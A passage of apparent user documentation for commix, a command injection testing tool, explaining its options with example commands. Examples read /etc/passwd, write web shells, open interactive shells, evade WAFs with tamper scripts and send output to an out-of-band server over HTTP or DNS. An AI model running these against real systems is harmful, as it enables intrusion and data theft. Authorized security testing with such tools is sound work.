python commix.py --url="http://www.target.com/vuln.php?addr=1" --file-read="/etc/passwd" 
```

### Write arbitrary content to a target file
Option: `--file-write=FILE`

This option enables you to remotely create or overwrite files on the target system. It is particularly useful for placing web shells, backdoors, or other malicious payloads when the target environment allows writing to the filesystem.

> [!NOTE]
> - Ensure the target directory is writable; otherwise, the operation will fail.
> - Use responsibly and only with explicit authorization to avoid legal issues.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1"  \
--file-write="local.txt"  \
--file-dest="/tmp/remote.txt"
```

### Set absolute target path for file write or upload 
Option: `--file-dest=FILE`

This option works in combination with `--file-write` to specify the exact destination path on the target system where files should be created or overwritten. It allows precise control over the location of file operations, ensuring payloads or scripts are placed in the desired directory for successful execution or persistence.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1"   \
--file-write="local.txt"  \
--file-dest="/tmp/local.txt"
```

---

# Modules

A **module** is a self-contained check for a vulnerability class that does not fit the normal
parameter-injection model - usually because the injection point is not a parameter at all. A module
is named with `--module`, runs in place of the standard detection flow, and is not selectable
through `--technique`. See [Module development](Module-development) for the anatomy of one.

### Activate the `shellshock` injection module
Option: `--module=MODULE`

The option takes the name of a registered module - `shellshock` is the one commix ships with. A
name that matches no module is reported before the target is contacted.

This option enables Shellshock ([`CVE-2014-6271`](https://nvd.nist.gov/vuln/detail/CVE-2014-6271) and related CVEs) testing module to identify vulnerabilities in `CGI` scripts that rely on the `Bash` shell. The Shellshock bug allows attackers to achieve unauthenticated remote code execution by injecting malicious payloads into specially crafted environment variables - commonly set via HTTP headers such as `User-Agent`, `Referer`, `Cookie`, or custom headers. When Bash processes these variables, it may incorrectly evaluate appended function definitions followed by arbitrary commands. This flaw is particularly critical in web server environments that expose `Bash` through `CGI` interfaces, enabling attackers to execute system-level commands remotely. Successful exploitation can result in full system compromise, data exfiltration, privilege escalation, or lateral movement across the network.

**What the module does:**  
- Injects through the `Cookie`, `User-Agent` and `Referer` headers, testing each with two payload
  shapes - [`CVE-2014-6271`](https://nvd.nist.gov/vuln/detail/CVE-2014-6271) and
  [`CVE-2014-6278`](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6278) - because a target
  patched against the first is not always patched against the second.
- Restricts testing to a single header when `-p` names one, so a known-good vector can be retested
  without walking the rest.
- Supports the out-of-band channel. With `--oob`, execution is proven and commands are run through
  an OAST interaction rather than the HTTP response, which reaches targets whose CGI output is
  discarded or never rendered.
- Once an injection point is confirmed, the enumeration options, the file access options and
  `--os-shell` all work against it exactly as they do for the standard techniques.
- Confirmed injection points are stored in the session, so a resumed run reports them immediately
  instead of retesting every header and CVE combination.

> [!NOTE]
> - Want to build your own module like this? Check out the [Module Development Guide](https://github.com/commixproject/commix/wiki/Module-development) for a full walkthrough on writing and integrating custom commix modules.

```bash
python commix.py --url="http://www.target.com/cgi-bin/status/" --module=shellshock
```

Proving execution out-of-band, where the CGI response carries nothing back:

```bash
python commix.py --url="http://www.target.com/cgi-bin/status/" --module=shellshock --oob
```

---

# Optimization options

Optimization options can be used to optimize the performance of the command injection process.

### Turn on all optimization switches

Switch: `-o`

This switch turns on every optimization switch at once, trading a little accuracy for speed. It is a shortcut for users who want the fastest possible run without setting each optimization individually.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" -o
```

### Disable persistent HTTP(S) connections

Switch: `--no-keep-alive`

Persistent (Keep-Alive) connections are used by default, since reusing a single connection across requests removes a TCP and TLS handshake from every one of them. This switch opts out and closes the connection after each request.

> [!NOTE]
> - Persistent connections are disabled automatically when they cannot be used, for example with `--http1.0`, a proxy, or digest authentication.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --no-keep-alive
```

### Concurrent HTTP(S) requests

Option: `--threads=THREADS`

This option specifies the maximum number of concurrent HTTP(S) requests (default is `1`, maximum `10`). It can improve performance during time-related data retrieval by resolving several output positions in parallel.

> [!NOTE]
> - Each position is still resolved serially, so raising this value increases the number of positions worked on at once, not the requests spent per position.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --threads=10
```

---

# Injection options

Injection options control how commix crafts and delivers payloads to exploit command injection vulnerabilities. They include techniques for encoding payloads, using tampering scripts, selecting injection methods, and evading Web Application Firewalls (WAFs) or other filtering mechanisms. These options help customize and optimize the command injection process for higher success rates and stealth.

### Test only specified parameter(s)
Option: `-p PARAMETER`

This option allows you to limit the scanning and testing process to specific input parameters instead of scanning all parameters indiscriminately. By targeting only selected parameters, you can significantly reduce the scope of testing, save time, and minimize unnecessary noise in the results.

Some parameters are left alone unless they are named here, because testing them says nothing about the application and usually costs the session: those holding an anti-CSRF token (`csrf`, `xsrf`, `token` or `nonce` in the name), those holding session or framework state (`PHPSESSID`, `JSESSIONID`, `ASP.NET_SessionId`, `__VIEWSTATE`, `__EVENTVALIDATION` and the like), and the cookies set by Google Analytics (`_ga`, `_gid`, `_gat`, `_gcl_au`, `__utm*`). Naming one of them here tests it anyway - the parameters skipped are only the ones nobody asked for.

> [!NOTE]
> - Multiple parameters can be specified as a comma-separated list.
> - Use this option to improve the precision and safety of your tests
> - Naming a standard HTTP header here tests that header even below the `--level` it would normally
>   require. Each one answers to several spellings: `ua`, `useragent` or `user-agent` for the
>   `User-Agent` header, `ref`, `referer` or `referrer` for `Referer`, and `host` for `Host`.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="id=2&addr=1&test=3" -p addr 
```

### Skip testing specified parameter(s)
Option: `--skip=PARAMS`

This option allows you to exclude specific parameters from the scanning and testing process. By skipping known safe or irrelevant parameters, you can focus the assessment on inputs that are more likely to be vulnerable, thereby improving scan efficiency and reducing noise in the results.

> [!NOTE]
> - A standard HTTP header can be skipped by name here too, under any of the spellings listed for
>   `-p` above.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1"  \
--data="id=2&addr=1&test=3"  \
--skip="test"
```

### Exclude parameters from testing by name
Option: `--param-exclude=REGEXP`

This option leaves alone every parameter whose name matches the regular expression given, which is how a session identifier, a signature or anything else a payload would only invalidate is kept out of the run.

> [!NOTE]
> - The expression is matched against the parameter's name and against the place it travels in, so either can be named.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --param-exclude="ses|token"
```

### Select testable parameters by place
Option: `--param-filter=PLACE`

This option tests only the parameters travelling in the places named - `GET`, `POST`, `COOKIE` or a header - and says nothing about the rest.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1" --param-filter="POST"
```

### Append custom string (to all injection payloads)
Option: `--suffix=SUFFIX`

This option appends a custom string or character sequence to every injection payload sent during testing. Appending such suffixes can help bypass input validation filters, fix syntax errors, or tailor payloads to the target’s specific parsing behavior. This technique is especially useful when the injection context requires closing quotes, comments, or other delimiters to maintain valid syntax and increase exploitation success.

> [!NOTE]
> - Combine with other options like `--prefix` or `--tamper` for complex payload customization.
> - Experiment with different suffixes depending on the target’s input parsing and filter behavior.
> - The string is added exactly once to each payload, and is applied whether or not `--prefix` is given as well.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --suffix="'"
```

### Prepend custom string (to all injection payloads)
Option: `--prefix=PREFIX`

This option prepends a custom string or character sequence to every injection payload sent during testing. Prepending prefixes can help bypass input validation filters, fix syntax errors, or adjust the payload to fit the target’s parsing context. It is particularly useful when the injection point expects certain opening characters - such as quotes, parentheses, or comment tokens - to form valid or exploitable input.

> [!NOTE]
> - Combine with other options like `--suffix` or `--tamper` for complex payload customization.
> - Experiment with different suffixes depending on the target’s input parsing and filter behavior.
> - The string is added exactly once to each payload, even when the injection boundary being tested already contains it.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --prefix="'"
```

### Use tamper scripts to modify payloads

Option: `--tamper=TAMPER`

This option applies one or more tamper scripts to the injection payloads, to get past Web Application Firewalls, filters, or input validation. Several scripts can be combined by separating their names with commas, and they are applied in a fixed order regardless of how they are listed. Use `--list-tampers` to see what is available.

> [!NOTE]
> - Combinations that would corrupt each other's output are rejected up front, with a message naming both scripts.
> - Single-quoted parts of a payload and shell keywords are left untouched, since rewriting either would stop the payload from running.
> - Providing this option also settles the matter when a WAF/IPS is detected: commix keeps to the scripts given here, rather than choosing any of its own.
> - A whitespace character picked by a script (e.g. `${IFS}`) suits the operating system it was picked for, so with multiple targets the choice is made again for each one.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tamper="space2ifs,randomcase"
```

### Select technique(s) to use during testing
Option: `--technique=TECH`

By default, commix tests all available command injection techniques to maximize the chances of detection. This option allows you to specify one or more particular injection techniques to use during the scan, tailoring the testing process to the target’s environment, defenses, or your preferred strategy. Selecting specific techniques can optimize scan speed and reduce noise when you have prior knowledge about the target’s behavior.

The letters below name the technique - how execution is proven. What is being injected into is chosen separately: command injection by default, or code injection with [`--eval`](https://github.com/commixproject/commix/wiki/Usage#test-for-code-injection). The two combine, so `--eval --technique="r"` looks for code injection and proves it results-based.

A technique is named for how its result comes back; what it reached is the injection type, reported alongside it and selectable on its own with [`--type`](https://github.com/commixproject/commix/wiki/Usage#select-injection-types-to-use-during-testing).

**Τechniques:**
- `(R)esults-based`: The output of an injected command is reflected directly in the server’s HTTP response, and read back from it. It is reported as a `classic` injection type. It is the most straightforward injection method, allowing immediate verification of successful command execution by analyzing the HTTP response content. For example, injecting `id` and observing the user and group information directly in the response body. This technique is highly effective when the vulnerable application does not sanitize or suppress command output in its responses.
- `(T)ime-based`: This technique does not rely on visible output; instead, it exploits blind injection by conditionally delaying the server's response. Payloads typically use commands (like `sleep` or `timeout`) to introduce measurable delays when specific conditions are met. By observing variations in response times, attackers can infer system behavior, evaluate boolean conditions, or extract data one bit at a time. Although inherently slower due to its indirect feedback mechanism, this approach is highly effective in restrictive environments where standard output channels are filtered, suppressed, or entirely unavailable.
- `(F)ile-based`: This `blind` injection technique writes the output of executed commands to a file on the server's filesystem, which is then read back to confirm successful execution. It requires either knowledge or educated guessing of a writable path on the server. When the file can be placed under the web server's document root, it is retrieved over HTTP. When this is not possible - due to file system restrictions, permission issues, or unknown writable locations - the payload falls back to a temporary directory (e.g., `/tmp`, `/var/tmp`, or `C:\Windows\Temp`) and the output is recovered through response delays instead. Both cases are reported as `File-based`; where the output file lives is a mechanism of the technique, not a technique of its own. It is particularly useful when direct command output is suppressed but file I/O is allowed.

> [!NOTE]
> - You can specify one or multiple techniques (e.g., `--technique="rt"`), with or without separating commas, in any case.
> - `E` and `O` are not among them: code injection is asked for with `--eval` and the out-of-band channel with `--oob`, each of which combines with any technique.
> - `C` named the first of them before it was renamed after how its result comes back, and is still read as `R`.
> - Combining techniques allows for a more comprehensive and flexible injection testing strategy.
> - For comprehensive details on each technique, including usage examples and requirements, refer to the [Techniques](https://github.com/commixproject/commix/wiki/Techniques) wiki.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --technique="rtf"
```

### Select injection type(s) to use during testing
Option: `--type=TYPE`

Where [`--technique`](https://github.com/commixproject/commix/wiki/Usage#select-techniques-to-use-during-testing) names how a result comes back, this option names what the result is - the injection type a finding is reported as - and runs every technique that reports it. It is the shorter way to ask for a whole class of technique when the distinction that matters is whether output is visible at all.

**Τypes:**
- `(C)lassic`: the injected command's output reaches the HTTP response, so it is read straight out of it. Reported as a `classic` injection type, and reached by the results-based technique alone.
- `(B)lind`: no output reaches the response, so execution is proven by what the target does instead of by what it says - a delay, or a file written and read back. Reported as a `blind` injection type, and reached by the time-based and file-based techniques.

> [!NOTE]
> - You can specify one or both types (e.g., `--type="cb"`), with or without separating commas, in any case.
> - This option and `--technique` cannot be used together - either name the techniques or name the type they report.
> - `--type="c"` is the same as `--technique="r"`, and `--type="b"` the same as `--technique="tf"`.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --type="b"
```

### Test for code injection
Option: `--eval[=LANG]`

commix tests for command injection by default. This switch points the same techniques at code the application evaluates at runtime instead, through `eval()` or a function like it (e.g. `assert()`, or `preg_replace()` with the `/e` modifier in `PHP`). What is injected changes; how execution is proven does not, so this combines with [`--technique`](https://github.com/commixproject/commix/wiki/Usage#select-techniques-to-use-during-testing).

Given on its own it covers every language that is supported - currently `php` and `python`. Naming one (e.g. `--eval="php"`) limits it to that language; short names are accepted, so `--eval="py"` and `--eval="python"` are the same, as they are for [`--interpreter`](https://github.com/commixproject/commix/wiki/Usage#use-an-alternative-interpreter-for-payloads).

> [!NOTE]
> - Every technique reaches the code injection sink, so `--eval` on its own tests all of them - results-based and blind code injection - and the out-of-band technique carries whichever sink it is given.
> - Naming none probes each supported language in turn, stopping at the first that answers, because nothing the target says identifies which language is evaluating the string. Where the heuristic recognises one, the techniques that follow speak that one rather than searching again - so the cost of the sweep is paid once, in the heuristic, and not again per technique.
> - When the heuristic test sees a parameter reaching such a function and this switch was not given, commix says so and asks whether to test for it; answering no carries on with the command injection tests.
> - `--technique="e"` selected this before the switch existed; it is no longer accepted, and this switch replaces it.
> - Some [tamper scripts](https://github.com/commixproject/commix/wiki/Usage#available-tamper-scripts) apply to an evaluation sink alone, rewriting the function a payload calls rather than the command it runs - `phphexname`, `phpconcat` and `phpserverheaders` for `PHP`, `pyhexname` for `Python`. They are skipped where the sink is a shell.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --eval
```

### Skip specified injection technique(s)
Option: `--skip-technique=TECH`

This option allows you to exclude specific command injection techniques from the scanning process. By skipping techniques that are known to cause false positives, instability, or undesired side effects on the target system, you can make your testing more precise, efficient, and safer.

> [!NOTE]
> - You can skip one or multiple techniques (e.g., `--skip-technique="tf"`).

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-technique="tf"
```

### Select or skip the boundaries a technique is tried with
Options: `--test-filter=TEST_FILTER`, `--test-skip=TEST_SKIP`

A technique does not send one payload. It sends the same payload wrapped in every **boundary** it has - and a boundary is a combination of four things: a command separator (`;`, `&`, `&&`, `|`, `||`, a newline, a carriage return), a prefix placed before it to close whatever the value sits inside (nothing, a separator, `'`, `"`), a suffix placed after it, and the whitespace character between them. Every one of those combinations is a separate request. These two options decide which of them are sent.

This sits one level below `--technique`. That option, with `--skip-technique`, decides which techniques run; these decide what each running technique actually puts on the wire. The two are kept apart: naming a technique here is refused and points at the option for it, rather than quietly repeating or contradicting it.

- `--test-filter` sends only the boundaries that match what it is given, and nothing else.
- `--test-skip` sends everything except the boundaries that match.

**What a value is matched against.** For each boundary, commix builds a line out of the boundary's own characters - prefix, separator and suffix run together - and its whitespace character, each also in percent-encoded form. The value is searched for in that line, ignoring case:

| Value | Matches |
|---|---|
| `";"` | every boundary whose prefix, separator or suffix is a semicolon |
| `"&&"` | the `&&` boundaries, but not the single `&` ones |
| `"&"` | both the `&` and the `&&` boundaries, since one contains the other |
| `"%0a"` | the newline boundaries, matched through their encoded form |
| `"'"` | every boundary that closes a single-quoted value (level 3 only) |

Several values are given by comma, the way every other list of values is - a boundary matching any one of them counts as matched:

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --test-filter=";"
python commix.py --url="http://www.target.com/vuln.php?addr=1" --test-skip="%0a"
python commix.py --url="http://www.target.com/vuln.php?addr=1" --test-skip=";,&,%0a"
```

To narrow both at once, use each option for what it is for:

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --technique="t" --test-filter="|"
```

**When this is worth reaching for.** Where the shape of a request is constrained by something other than the target: a proxy in front of the application that rejects a newline, a value that ends up somewhere a semicolon cannot travel, or a boundary already known to work that is worth going straight back to. It also cuts the number of requests a run spends, which matters against a target being tested gently.

> [!NOTE]
> - Each value is read as a regular expression where it is one, and as the plain characters it is made of where it is not. `--test-filter="|"` therefore selects the pipe boundaries rather than matching everything, and `--test-skip="$("` is the substitution boundary rather than an error.
> - Two of the separators are a newline and a carriage return, which cannot be typed on a command line as themselves. They are matched through their encoded form, so `--test-skip="%0a"` is what drops the newline one.
> - Which boundaries exist at all is decided by `--level`: the quote prefixes and suffixes only come into play at level 3. Filtering for one the current level does not have simply leaves nothing to send.
> - A run that finds nothing while one of these is in force says so, because a boundary that was never sent cannot have been answered.

### Set maximum output length
Option: `--maxlen=MAXLEN`

This option defines the maximum length of output data to be retrieved during time-based delay injection techniques. By limiting the size of extracted data (default is `10000` characters), it helps prevent excessively long response times that could slow down the scan or cause timeouts. Using this option ensures more efficient scanning by balancing thoroughness with practical time constraints, especially when extracting large amounts of data via timing delay injection methods.

> [!NOTE]
> - Decreasing this value can speed up scans but may truncate output.
> - Increasing it may slow the scan and risk longer delays on slow or unstable targets.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --maxlen=500 
```


### Set delay duration
Option: `--time-sec=SECONDS`

This option specifies the time delay used in timing delay injection payloads to measure response time differences. It defines the duration the target server is instructed to pause, enabling accurate detection of timing delay vulnerabilities.

> [!IMPORTANT]
> The option applies **only to the time-related techniques** - time-based and tempfile-based -
> because those are the two that infer the answer from how long the response takes.
> It has no effect on the results-based, file-based or out-of-band techniques, which read the output
> instead of timing it, so setting it while running only those changes nothing.

> [!NOTE]
> - The default is `0`, which means the delay is derived from the target rather than fixed: it is raised to a minimum safe delay based on the target's own measured response time, and auto-increased further if the responses turn out to be inconsistent.
> - A value you set is treated as a floor, not an override. If it is below the minimum safe delay, the safe delay is used instead and a `debug` line reports the value actually in force.
> - Before the first timing comparison, a baseline of clean response times is sampled so that a delay is judged against the target's normal latency rather than a fixed threshold.
> - The payloads count the delay in whole seconds, so a fractional value (e.g. `2.5`) is rounded and the value actually used is reported.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --time-sec=5
```

### Set web server temporary directory path for file uploads
Option: `--tmp-path=PATH`

This option sets the absolute path to the temporary directory on the web server, used for file upload or write operations. It ensures that commix can correctly locate a writable directory for storing files during exploitation attempts.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tmp-path="/tmp"
```

### Set web server document root directory for file operations
Option: `--web-root=PATH`

This option defines the web server's document root directory to assist with file write or upload operations. It helps commix accurately place files within the web-accessible directory structure during exploitation.

> [!NOTE]
> - Given nothing, commix starts from the document root the recognised web server keeps by default -
>   `Apache`, `nginx`, `Microsoft-IIS`, `Tomcat`, `Jetty`, `Caddy`, `LiteSpeed`, `openresty` and
>   `lighttpd` are each known by the one they use, on the operating system that was identified. Name
>   this option where the target keeps its own somewhere else.
> - A stored finding names the document root it was found with, and that path is written into the
>   payload itself. Resuming it with a different `--web-root` therefore cannot honour the new one:
>   commix says which root the stored finding uses and replays it with that, rather than leaving the
>   value given now to look as though it were in use. Use `--flush-session` to test the new one.
>   The same holds for [`--tmp-path`](https://github.com/commixproject/commix/wiki/Usage#set-web-server-temporary-directory-path-for-file-uploads),
>   [`--interpreter`](https://github.com/commixproject/commix/wiki/Usage#use-an-alternative-interpreter-for-payloads)
>   and [`--time-sec`](https://github.com/commixproject/commix/wiki/Usage#set-delay-duration),
>   which a stored payload is built around in the same way.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --web-root="/var/www/html"
```

### Use an alternative interpreter for payloads
Option: `--interpreter=INTERPRETER`

This option builds both detection and exploitation payloads with an alternative interpreter instead of native OS shell syntax. This is particularly useful when the default system shell is restricted or unavailable. Currently, commix supports `Python`, named either way round - `--interpreter="py"` and `--interpreter="python"` are the same, as they are for [`--eval`](https://github.com/commixproject/commix/wiki/Usage#test-for-code-injection). By leveraging the `Python` interpreter, which is commonly present on many systems, commix can bypass certain command execution limitations imposed by security controls or system configurations.

> [!NOTE]
> - Before using this option, ensure that the target system has `Python` installed and accessible.
> - The alternative interpreter paths are experimental and are not supported by every technique.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --interpreter="python"
```

### Execute a single OS command on the target and show output
Option: `--os-cmd=COMMAND`

This option instructs commix to execute a single operating system command on the target if a command injection vulnerability is confirmed. Rather than launching an interactive shell, it performs one-off command execution and displays the command output directly in the console. 

It can be useful for:
- Quickly verifying exploitability of a suspected injection point.
- Extracting specific data (e.g., file contents, system info) in a non-interactive manner.
- Reducing noise during stealthy testing or proof-of-concept phases.

> [!NOTE]
> - Output is limited to that of a single command.
> - Some complex commands requiring interactive input or long execution may not behave as expected.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --os-cmd="uname -a"
```

### Prompt for an interactive command shell
Switch: `--os-shell`

This option opens an interactive pseudo-terminal on the target once a command injection vulnerability is confirmed, instead of executing a single command and exiting. The shell starts in the `os_shell` mode and can switch to the reverse and bind TCP modes, as described in [Getting shells](Getting-shells).

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --os-shell
```

### Force OS detection to Windows or Unix/Linux for tailored payloads
Option: `--os=OS`

This option manually sets the target's operating system to either `Windows` or `Unix-like` (case-insensitive; `Unix` is accepted too). It overrides Commix’s automatic OS detection and tailors payloads, encodings, and command syntax based on the specified platform. Setting the correct OS improves payload accuracy, reliability, and effectiveness, especially in command execution and post-exploitation phases. 

It can be useful when:
- The automatic detection is inconclusive or fails due to limited response feedback.
- You already know the target OS based on reconnaissance or headers.
- You want to bypass detection entirely for faster or stealthier testing.

> [!NOTE]
> - Left unset, commix works the operating system out in order: what the target's own banner and
>   headers name it as, then - where they name nothing - what its answer to a probe of each shell
>   says, `POSIX` and `cmd.exe` both being tried rather than one being assumed. Only where neither
>   answers is the question put to you, and answering "no" there is a fair answer: both shells are
>   then carried through the run instead of one being guessed at.
> - When unsure, run commix without this option first and review the detected OS - if misidentified, re-run with `--os` manually set to ensure correct payload behavior.
> - Nothing overrules this value silently. Where a server banner or a heuristic points at the other operating system, commix says so and asks whether to carry on with the one you named or with the one it found; under `--batch` the one it found is kept.

### Prove exploitation of the injection point(s) found
Switch: `--proof`

A run reports an injection point because a payload behaved the way an injectable parameter would. This switch asks the question again, separately, and writes down the answer: after everything else has finished, each point found is put through an experiment of its own, and the outcome is printed and saved to `proof.txt` beside the run's other output.

The experiment is a value the target cannot have known in advance - two seven-digit numbers drawn at random after the scan started - which the target is asked to add together. A number that large is in no page, no cache and no reflection, so only something that executed could return it. How it is asked depends on what the technique can carry back:

- A technique that returns output is asked for the sum directly and must return it.
- A technique that answers through a delay cannot return anything, so it is asked twice: whether the sum equals the right answer, and whether it equals one more than the right answer. Only a target that is working the sum out answers slowly to the first and quickly to the second.

Each entry records the challenge, what was sent, what came back, what the unmodified page contains (so an answer that was simply on the page anyway is caught), the requests and time spent, and a verdict:

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proof
```

```
commix proved exploitation of the following injection point(s):
---
Target:              http://www.target.com/vuln.php?addr=1
Back-end:            Unix-like
Verified:            2026-09-21 16:44:05

Parameter:           addr (GET)
Technique:           results-based
Challenge:           the target must work out 5170827 + 7879099 = 13049926, drawn at random after the scan started
                     (the product is in no page, cache or reflection - only something that executes could return it)
                     sent:      echo MVBTAS$((5170827+7879099))MVBTAS
                     answered:  MVBTAS13049926MVBTAS
                     spent:     0.03s
Control:             the unmodified page does not contain the answer: confirmed
Verdict:             PROVEN - the target executed what was sent and returned the result
---
```

> [!NOTE]
> - A point that cannot be proved is reported as `NOT PROVEN` rather than dropped - the finding stands, but it is not evidence on its own. Where a WAF/IPS was met, that is said too, since a blocked output channel looks the same as no execution.
> - This is written to be handed to somebody who was not there: it names the target, the parameter, the back-end, the time, and what makes the answer impossible to fake.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --os="Windows"
```

### Specify MSF installation path
Option: `--msf-path=PATH`

This option sets the absolute installation path of the [`Metasploit Framework (MSF)`](https://github.com/rapid7/metasploit-framework), enabling commix to interface with MSF's post-exploitation capabilities. When correctly configured, commix can invoke MSF modules to facilitate tasks such as session management, privilege escalation, or establishing reverse shells once a successful injection has been confirmed. This integration is especially valuable in advanced exploitation workflows, providing a seamless bridge between vulnerability detection and active exploitation within the MSF ecosystem. 

It can be useful for:
- Leveraging MSF's payloads and listeners directly from commix.
- Automating post-exploitation steps once a shell is obtained.
- Aligning with red team tools and methodologies.

> [!NOTE]
> - MSF must be properly installed and accessible at the specified path.
> - Permissions may be required to execute MSF commands or modules from commix.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --msf-path="/opt/metasploit-framework"
```

---

### Use an out-of-band channel

Switch: `--oob`

This switch tells commix to confirm and exploit injection points over an out-of-band (OAST) channel instead of the HTTP response. The payload makes the target reach out to a server commix is listening on, so a vulnerability is proven by the interaction that arrives rather than by anything the application returns.

It is the answer to injection points that produce no output and no reliable timing signal, and it applies to command injection, dynamic code evaluation, and the Shellshock module alike.

Command output travels back over the same channel: in a single request where the target has an HTTP client, or hex-encoded across DNS labels where a name lookup is all that leaves the host - either way far fewer requests than the time-based technique, which spends several per character.

Each payload also carries a sum for the target to work out, and the result has to come back for the finding to count. An interaction on its own only shows that something reached the server, which a filtering appliance fetching URLs out of a parameter would do just as well; a shell that actually ran the command returns the sum's result.

The channel backs the heuristic test as well. The results-based heuristic reads its answer out of the response, so it cannot see the very points this switch exists for - without `--oob` such a parameter is reported as probably not injectable, and with `--smart` it would be skipped altogether.

> [!NOTE]
> - The channel is opt-in, because by default it involves a public third-party server. Use `--oob-server` to keep everything in-house.
> - Supplying any other `--oob-*` option turns the channel on by itself.
> - The target needs a way out. On Unix-like systems commix tries `curl`, `wget` and `python`, plus a name lookup (`nslookup`, falling back to `getent hosts`, `host` and `ping`, since none of them is present everywhere). Windows targets try `curl.exe` (shipped in System32 since Windows 10 1803), a name lookup, and `powershell` - `certutil` is deliberately left out, as it blocks for over a minute per request.
> - Both kinds of client are tried, and the one that carries output back whole is preferred: an HTTP client wins when it reaches the server, and the name lookup is the fallback for a host that lets nothing else out. The finding names the channel it came back over, e.g. `out-of-band (over DNS) blind technique`.
> - A name lookup carries command output too - hex-encoded, a chunk to a label, numbered so the pieces can be put back in order - so `--os-shell` works over DNS alone.
> - `--interpreter=python` says the target has Python, so that client is tried first.
> - Payloads use the same scheme the server is reached on, so command output is not sent in the clear unless `--oob-server` names a plain-HTTP server. Use `--oob-scheme` where the target's own TLS or egress rules call for the other one.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob
```

### Self-hosted out-of-band server

Option: `--oob-server=OOB_SERVER`

This option points commix at your own interactsh server instead of the public one, so that neither the payloads nor the recovered command output pass through infrastructure you do not control. The payload domain is taken from the server itself, and the scheme may be omitted.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob-server="oob.yourdomain.com"
```

### Out-of-band server authentication token

Option: `--oob-token=OOB_TOKEN`

This option supplies the authentication token of a self-hosted out-of-band server that requires one.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob-server="oob.yourdomain.com" --oob-token="SECRET"
```

### Out-of-band client

Option: `--oob-transport=OOB_TRANSPORT`

This option pins the client the payload uses to reach the out-of-band server, instead of letting commix try them in turn. Accepted values are `curl`, `wget`, `python` and `dns` on Unix-like targets, and `curl`, `dns` and `powershell` on Windows ones.

It is worth setting when the target's egress is already known: `--oob-transport=dns` skips the HTTP clients on a host that only resolves names, and naming an HTTP client skips the rest of the sweep. With a client pinned, commix draws no conclusion about the others, so it does not report them as unreachable.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob --oob-transport="dns"
```

### Out-of-band scheme

Option: `--oob-scheme=OOB_SCHEME`

This option sets the scheme the payload's URL carries, `http` or `https`, independently of how commix itself reaches the server. Payloads default to the server's own scheme, which is HTTPS for the public one.

It matters where the target cannot manage TLS as the server requires it - an older Windows host whose PowerShell defaults to TLS 1.0, for instance - or where only one of the two ports is allowed out. A non-default port named in `--oob-server` is carried into the payload's URL as well.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob --oob-scheme="http"
```

### Out-of-band polling interval

Option: `--oob-poll=OOB_POLL`

This option sets how many seconds commix waits between polls of the out-of-band server (default is `5`). Lowering it shortens the delay before an interaction is noticed, at the cost of more requests to the server.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob --oob-poll=2
```

### Out-of-band interaction timeout

Option: `--oob-timeout=OOB_TIMEOUT`

This option sets how many seconds commix waits for an interaction to arrive before giving up on it (default is `10`). Raise it for targets whose outbound traffic is slow or heavily filtered.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --oob --oob-timeout=30
```

---

# Detection options

Detection options control how commix identifies potential command injection vulnerabilities on the target application. These settings determine the scope, depth, and techniques used during initial testing phases, balancing thoroughness with scan efficiency. They help customize the detection process to fit various target environments and testing needs.

### Level
Option: `--level=LEVEL`

This option specifies the thoroughness level of the injection tests, ranging from `1` (light) to `3` (most thorough). Higher levels execute a larger number of payloads and perform more extensive checks, improving detection accuracy and reducing false negatives. However, increasing the level also extends the scan duration, so choose a balance between speed and comprehensiveness based on your testing needs.

**Levels:**
- `1`: Performs basic injection tests on URL parameters and POST data only. This level is faster and suitable for quick assessments or when minimizing requests.
- `2`: Includes all `Level 1` tests, plus injection testing in HTTP cookies. Additionally, `Level 2` runs an extensive suite of injection payloads to increase the likelihood of detecting more complex vulnerabilities.
- `3`: Includes all `Level 2` tests, plus injection testing in HTTP headers (such as `User-Agent`, `Referer`, etc.). `Level 3` also executes the most extensive and comprehensive set of payloads and techniques to uncover hidden or sophisticated injection points.

> [!NOTE]
> - Use higher levels when initial scans are inconclusive or to detect complex injection vectors.  

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --level=3
```

### Skip the mathematic calculation during the detection phase
Switch: `--skip-calc`

To confirm that a payload really executed, commix asks the target to work out a random sum and print the answer between two markers - an answer only something that evaluated the expression can produce. On a Unix-like target that arithmetic is written as `$((5020+8180))`, and a shell metacharacter followed by arithmetic expansion is a shape web application firewalls match on. Where that is what gets the request blocked, this switch replaces the sum with a marker the target has to run a command to echo back, so the proof still requires execution but the arithmetic notation never leaves your machine.

